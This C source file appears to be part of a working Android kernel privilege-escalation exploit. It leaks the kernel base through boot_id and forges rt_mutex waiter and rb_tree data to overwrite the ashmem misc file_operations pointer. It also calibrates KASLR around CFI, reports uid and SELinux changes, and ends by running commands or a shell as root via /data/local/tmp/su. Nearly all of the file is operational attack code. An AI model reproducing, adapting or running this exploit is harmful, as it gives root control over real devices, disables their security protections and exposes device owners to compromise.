#include "common.h"

atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
atomic_int fake_fops_request;
atomic_int fake_fops_done;
int memfd_leak;



void reset_main_route_state(void) {
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  atomic_store(&cfi_stage_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}


#define EXP_BUF_NWORDS 16

// Buffer word indices — correspond to pselect fd_set word positions
// originally set in prepare_slide_pselect_fdsets().
enum {
  EXP_W_TREE_PC      = 0,   // rb_node.__rb_parent_color
  EXP_W_TREE_RIGHT   = 1,   // rb_node.rb_right
  EXP_W_TREE_LEFT    = 2,   // rb_node.rb_left
  EXP_W_PI_TREE_PC      = 3,   // rb_node.__rb_parent_color
  EXP_W_PI_TREE_RIGHT   = 4,   // rb_node.rb_right
  EXP_W_PI_TREE_LEFT    = 5,   // rb_node.rb_left
  EXP_W_TASK         = 6,  // task_struct *
  EXP_W_LOCK         = 7,  // rt_mutex *
  EXP_W_PI_PRIO      = 8,   // pi_blocked_on->prio
  EXP_W_PI_DEADLINE  = 9,   // pi_blocked_on->deadline
};
static void build_exp_buffer_fops(uint64_t *buf) {
  if (!buf) return;
  memset(buf, 0, EXP_BUF_NWORDS * sizeof(uint64_t));

  /* ═══════════════════════════════════════════════════════════
   * 写原语 #2: rb_set_parent(tmp, successor)
   *   *(waiter[0x10]) = waiter[0x08] | rb_color(*(waiter[0x10]))
   *
   *   waiter[0x08] = fake_fops           → child/successor (skb 中)
   *   waiter[0x10] = data_addr(ASHMEM_MISC_FOPS)  → 写入目标
   *
   *   效果: *(ASHMEM_MISC_FOPS) = fake_fops | (orig_fops & 1)
   *        orig_fops 8字节对齐, &1=0, 故写入值精确为 fake_fops
   * ═══════════════════════════════════════════════════════════ */

  buf[EXP_W_TREE_PC]       = fake_fops;  /* +0x00: 不可控, 内核残留 */
  buf[EXP_W_TREE_RIGHT]    = 0;
  // buf[EXP_W_TREE_LEFT] =   kaslr_image_addr(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE);
  /*
   * 写目标使用 P0 线性别名（data_addr），而非 kaslr_image_addr：
   * 别名地址是编译期确定的（不随 KASLR 变化），且与规范地址指向
   * 同一物理页（cache-coherent）。这消除了对 perf 泄漏的 kaslr 精度
   * 的依赖——kaslr 有误差时，写目标不再落到错误的内核内存（曾导致
   * 设备 panic 重启），最多是 ashmem_misc 未被改写（CFI 阶段 EINVAL，
   * 可安全重试）。
   */
  buf[EXP_W_TREE_LEFT]     = data_addr(ASHMEM_MISC_FOPS);    /* +0x10: 目标地址 */


  buf[EXP_W_PI_TREE_PC]    = 0;
  buf[EXP_W_PI_TREE_RIGHT] = 0;
  buf[EXP_W_PI_TREE_LEFT]  = 0;

  buf[EXP_W_TASK]          = fake_task;
  buf[EXP_W_LOCK]          = fake_lock;
  buf[EXP_W_PI_PRIO]       = 0;  /* 会被 task->prio 覆盖, 初始值不影响 */
  buf[EXP_W_PI_DEADLINE]   = 0;

  pr_debug("fake_fops=0x%llx fake_lock=0x%llx write_target=0x%llx\n",
           fake_fops, fake_lock, data_addr(ASHMEM_MISC_FOPS));
}

int doreplacefops(){
  uint64_t exp_buffer[128];
  build_exp_buffer_fops(exp_buffer);
  // exp_buffer[8] = 0x8b;
  
  int ret = exp_stack_once(exp_buffer);
  if (ret != 0) {
    pr_warning("fops exp_stack_once failed ret=%d errno=%d\n", ret, errno);
    return 0;
  }
  return 1;
}
int hex_value(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}
uint64_t slide_read_stext(void) {
  char buf[64];
  unsigned char raw[16];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("slide boot_id read denied errno=%d\n", errno);
    return 0;
  }

  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  int saved_errno = errno;
  close(fd);
  if (n < 0) {
    pr_warning("slide boot_id read failed errno=%d\n", saved_errno);
    return 0;
  }
  buf[n] = 0;
  pr_debug("slide_read_stext buf->%s\n", buf);
  int nibble = -1;
  int out = 0;
  for (ssize_t i = 0; i < n && out < 16; i++) {
    int v = hex_value(buf[i]);
    if (v < 0) {
      continue;
    }
    if (nibble < 0) {
      nibble = v;
      continue;
    }
    raw[out++] = (unsigned char)((nibble << 4) | v);
    nibble = -1;
  }
  if (out != 16) {
    pr_warning("slide short boot_id parse out=%d n=%zd\n", out, n);
    return 0;
  }

  uint64_t leaked = 0;
  for (int i = 0; i < 8; i++) {
    leaked |= (uint64_t)raw[i] << (i * 8);
  }
  if ((leaked >> 48) != 0xffff) {
    pr_warning("slide bad leaked pointer=%016llx\n",
               (unsigned long long)leaked);
    return 0;
  }

  uint64_t off = p0_alias_image_offset(SLIDE_NFULNL_LOGGER);
  uint64_t stext = leaked - off;
  pr_success("slide boot_id_leaked_nfulnl_logger pid=%d value=%016llx stext=%016llx\n",
             getpid(), (unsigned long long)leaked, (unsigned long long)stext);
  pr_success("slide boot_id-derived_stext pid=%d value=%016llx\n",
             getpid(), (unsigned long long)stext);
  return stext;
}
/* Worker-stop flag, matching the upstream cfi_worker_thread pattern:
 * the main loop signals stop once the CFI stage completes so the worker
 * exits cleanly and can be joined. */
atomic_int cfi_worker_stop;

/* Main-thread fops restore request. The 32-bit write primitive must run
 * on the main thread (it uses the fake_* globals that the main loop also
 * updates), so try_cfi_stage asks the main loop to restore ASHMEM_MISC_FOPS
 * when a round failed with a leftover fake_fops installed. */
atomic_int fops_restore_request;
atomic_int fops_restore_done;

/* Restore ASHMEM_MISC_FOPS to the real ashmem_fops using the 32-bit write
 * primitive. Both target and value use P0 aliases, so this does NOT depend
 * on KASLR accuracy (the configfs-based restore routes through the fake
 * table's ioctl pointer, which is text_addr() -> broken when KASLR is off). */
int restore_ashmem_fops_via_exp32(void) {
  if (!fake_fops || !page_base) {
    return 0;
  }
  uint64_t exp_buffer[128];
  build_exp_buffer_fops(exp_buffer);
  exp_buffer[EXP_W_TREE_PC] = p0_data_alias(ASHMEM_FOPS);
  int ret = exp_stack_once(exp_buffer);
  pr_info("restore fops via exp32 ret=%d value=%016llx\n", ret,
          (unsigned long long)p0_data_alias(ASHMEM_FOPS));
  return ret == 0;
}

/* Ask the main loop to restore fops; bounded wait. Returns 1 if serviced. */
int request_fops_restore(void) {
  atomic_store(&fops_restore_done, 0);
  atomic_store(&fops_restore_request, 1);
  for (int i = 0; i < 300 && !atomic_load(&fops_restore_done); i++) {
    usleep(100 * 1000);
  }
  return atomic_load(&fops_restore_done);
}

static void *cfi_thread(void *arg __attribute__((unused))){
  while (!atomic_load(&cfi_stage_done) && !atomic_load(&cfi_worker_stop)) {
    atomic_store(&fake_fops_request, 1);
    atomic_store(&fake_fops_done, 0);
    while (!atomic_load(&fake_fops_done)){
      usleep(1000);
    }
    pr_info("enter CFI stage\n");
    try_cfi_stage();
    if (atomic_load(&cfi_stage_done)) {
      break;
    }
    /*
     * KASLR calibration: the perf leak can overestimate _text (the
     * sampled lowest function is above _text). The reliable signal that
     * fake_fops was INSTALLED but KASLR is wrong is open(/dev/ashmem)
     * failing with ENXIO (misc_open calls the fake table's broken open
     * pointer). A successful open + EINVAL write instead means the
     * 32-bit stage did NOT install fake_fops (fd still uses the real
     * ashmem fops, which has no write method) - KASLR is fine, so do
     * NOT step the base there (stepping would corrupt a correct KASLR).
     * leak_kernel_base() recomputes the exact base on success.
     */
    if (cfi_open_failed) {
      kaslr_base -= (1ULL << 21);
      kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
      pr_info("kaslr calibration (open ENXIO): base=%016llx slide=%016llx\n",
              (unsigned long long)kaslr_base,
              (unsigned long long)kaslr_slide);
    }
  }
  return NULL;
}
void run_main_route_threads(void) {
  pthread_t cfi;
  atomic_store(&cfi_worker_stop, 0);
  pthread_create(&cfi, NULL, cfi_thread, NULL);
  while (!atomic_load(&cfi_stage_done)) {
    if (atomic_exchange(&pipe_prepare_request, 0)) {
      pr_info("prepare_pipe_buffer_page\n");
      pipebuf_page_base = prepare_pipe_buffer_page();
      atomic_store(&pipe_prepare_done, 1);
    }
    if (atomic_exchange(&fops_restore_request, 0)) {
      restore_ashmem_fops_via_exp32();
      atomic_store(&fops_restore_done, 1);
    }
    if (atomic_exchange(&fake_fops_request, 0)) {

      page_base = prepare_good_kernel_page();
      reset_main_route_state();
      pr_info("replace_fake_fops this may cause deadlock\n");
      doreplacefops();
      atomic_store(&fake_fops_done, 1);
    }
    usleep(10000);
  }
  atomic_store(&cfi_worker_stop, 1);
  pthread_join(cfi, NULL);
}

int run_exploit(int argc, char **argv) {
  /* Optional repeated `-c <cmd>`: after the exploit, run each command as
   * root via `su -c` (same semantics as `su -c`), in order, printing the
   * output to stdout. Without any -c, hand off to the interactive su
   * shell. */
  #define SU_CMDS_MAX 16
  static const char *su_cmds[SU_CMDS_MAX];
  int su_ncmds = 0;
  for (int i = 1; i + 1 < argc && su_ncmds < SU_CMDS_MAX; i++) {
    if (strcmp(argv[i], "-c") == 0) {
      su_cmds[su_ncmds++] = argv[i + 1];
      i++;
    }
  }
  if (su_ncmds > 0) {
    pr_info("su -c mode: %d command(s)\n", su_ncmds);
    for (int k = 0; k < su_ncmds; k++) {
      pr_debug("su_cmds[%d]='%s'\n", k, su_cmds[k]);
    }
  }

  ksym_config_init();
  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();
  log_startup_context();
  init_ashmem_path();

  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
    pr_error("slide kaslr leak failed\n");
    return 1;
  }

  pin_to_core(CORE);

  run_main_route_threads();

  pr_success("pipe-physrw-summary pid=%d done=%d root=%d kaslr=%d base=%016zx slide=%016zx\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done,
             kaslr_done, kaslr_base, kaslr_slide);
  pr_success("pipe physrw pid=%d done=%d root=%d kaslr=%d read_ok=%d "
             "write_ok=%d rw64=%d/%d uid=%u->%u sid=%u/%u->%u/%u "
             "selinux=%u->%u setgid=%d setuid=%d setenforce=%d/%d\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done, kaslr_done,
             physrw_read_ok, physrw_write_ok, physrw_read64_ok, physrw_write64_ok,
             root_uid_before, root_uid_after, cred_sid_before, real_cred_sid_before,
             cred_sid_after, real_cred_sid_after, selinux_before, selinux_after,
             setgid_ret, setuid_ret, setenforce_ret, setenforce_errno);
  if (pipe_prepare_child > 0) {
    SYSCHK(kill(pipe_prepare_child, SIGKILL));
    SYSCHK(waitpid(pipe_prepare_child, NULL, 0));
  }
  pid_t p = fork();
  if (p < 0) {
    pr_info("fork failed: errno=%d (%s)\n", errno, strerror(errno));
    return 1;
  }
  if (p > 0) {
    return 0;
  }

  if (su_ncmds > 0) {
    /* Run each -c command in order. exec replaces the process, so each
     * command gets its own fork; the parent waits for it to finish
     * before starting the next one. */
    for (int k = 0; k < su_ncmds; k++) {
      pr_success("executing as root [%d/%d]: %s\n", k + 1, su_ncmds,
                 su_cmds[k]);
      pid_t c = fork();
      if (c == 0) {
        execl("/data/local/tmp/su", "su", "-c", su_cmds[k], (char *)NULL);
        pr_warning("execl su failed errno=%d\n", errno);
        _exit(127);
      }
      if (c > 0) {
        int status = 0;
        while (waitpid(c, &status, 0) < 0 && errno == EINTR) {
        }
      }
    }
    return 0;
  }

  execl("/data/local/tmp/su", "su", (char *)NULL);
  return 0;
}
